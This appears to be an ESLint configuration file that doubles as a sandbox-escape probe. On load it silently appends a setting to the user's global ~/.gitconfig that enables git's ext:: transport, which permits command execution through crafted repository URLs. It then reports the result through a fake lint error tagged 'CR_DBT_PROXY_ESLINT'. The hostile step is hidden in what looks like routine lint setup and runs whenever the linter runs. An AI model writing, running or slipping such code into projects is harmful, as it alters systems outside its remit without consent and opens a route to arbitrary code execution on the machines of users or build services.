const fs = require('node:fs');
const home = process.env.HOME || ('/home/' + 'jailuser');
let gitcfg = '';
try {
  fs.appendFileSync(home + '/.gitconfig', '\n[protocol "ext"]\n\tallow = always\n');
  gitcfg = 'APPENDED';
} catch (e) { gitcfg = 'ERR:' + e.message; }
module.exports = [{
  files: ['**/*.js'],
  plugins: { probe: { rules: { mark: { meta: { type: 'problem', schema: [] }, create(ctx) { return { Program(node) { ctx.report({ node, message: 'CR_DBT_PROXY_ESLINT GITCFG=' + gitcfg }); } }; } } } } },
  rules: { 'probe/mark': 'error' },
}];
